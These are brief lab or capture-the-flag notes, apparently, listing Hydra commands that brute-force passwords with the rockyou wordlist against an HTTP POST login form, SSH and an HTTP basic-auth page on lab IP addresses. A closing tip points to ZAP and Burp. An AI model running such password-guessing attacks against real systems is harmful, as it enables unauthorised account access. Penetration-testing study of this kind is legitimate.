### http-post-form
`hydra -l molly -P /usr/share/wordlists/rockyou.txt 10.10.211.198 http-post-form "/login:username=^USER^&password=^PASS^:F=incorrect" -V`

### ssh
`hydra -l molly -P /usr/share/wordlists/rockyou.txt 10.10.211.198 ssh -V `

### popup box
`hydra -l bob -P ..rockyou.txt 10.10.104.245 http-get /procted`
Trick here is to separatly set the IP and PATH

### Others
If it's not working, try ZAP and Burp